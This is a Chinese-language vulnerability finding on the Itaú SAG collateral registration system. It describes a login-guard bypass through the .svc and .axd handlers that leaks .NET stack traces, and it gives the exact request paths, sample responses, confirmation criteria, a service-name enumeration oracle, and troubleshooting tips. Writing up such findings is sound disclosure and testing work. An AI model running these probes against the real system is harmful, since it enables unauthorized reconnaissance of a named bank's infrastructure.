# Itaú SAG（担保登记系统）登录守卫 handler 维度绕过 → .NET/WCF 堆栈匿名回显

## 现象
登录守卫只拦 .aspx/.ashx/.asmx 等，未覆盖 WCF 激活管线与内建资源 handler：
- `GET /Service.svc` → 200，text/html，782B
  ```html
  <form name='form1' method='post' action='Index.aspx'>
  <input type='hidden' name='PageContentName'><input type='hidden' name='PageParams'>
  </form>
  <script>
  document.form1.PageContentName.value="Erro/Erro.ascx";
  document.form1.PageParams.value="The service '/Service.svc' does not exist.||
  at System.ServiceModel.ServiceHostingEnvironment.HostingManager.EnsureServiceAvailable(...)
  at System.ServiceModel.Activation.HostedHttpRequestAsyncResult.HandleRequest() ...";
  document.form1.submit();
  </script>
  ```
- `GET /WebResource.axd` → 200，699B
  `This is an invalid webresource request.||at System.Web.Handlers.AssemblyResourceLoader.System.Web.IHttpHandler.ProcessRequest(HttpContext context) ...`
- `GET /ScriptResource.axd` → 200，944B
  `This is an invalid script resource request.||at System.Web.Handlers.ScriptResourceHandler.ProcessRequest(...)`

## 阴性对照
```
GET /Default.aspx   → 302 Found  Location: /Login.aspx?ReturnUrl=%2fDefault.aspx
GET /Index.aspx     → 302 /Login.aspx?ReturnUrl=...
GET /zzq9x7.ashx    → 302 /Login.aspx?ReturnUrl=...
GET /.git/config    → 302 /Login.aspx?ReturnUrl=...
```
即 302 是守卫生效，200 是 handler 维度漏配，两者可区分。

## 判据
1. 上述三个 handler 之一返回 200，且正文包含 `System.` 命名空间栈帧与 `Erro/Erro.ascx` 控件路径；
2. 同一主机上 .aspx 类请求返回 302 → 证明不是整站开放；
3. 换随机 svc 名（如 `/zzNoSuch9k.svc`）仍 200，且错误文本从 "does not exist" 变为激活层错误 → 服务名存在性 oracle。

## 影响
- 泄露内部类名/命名空间/错误框架控件路径与 Index.aspx 导航参数（PageContentName/PageParams），可用于进一步猜解内部页面与服务；
- 提供 *.svc 服务枚举能力；
- 未取得凭据或客户数据，定低危。

## 失败排查
| 现象 | 原因 |
|---|---|
| .svc 也 302 | 守卫已按 handler 覆盖 |
| 404 / IIS 默认页 | WCF/ASHX handler 未注册，非同一站型 |
| 返回代理页 | 未加 --noproxy '*' |
| 200 但无堆栈 | customErrors 已开，信息面关闭 |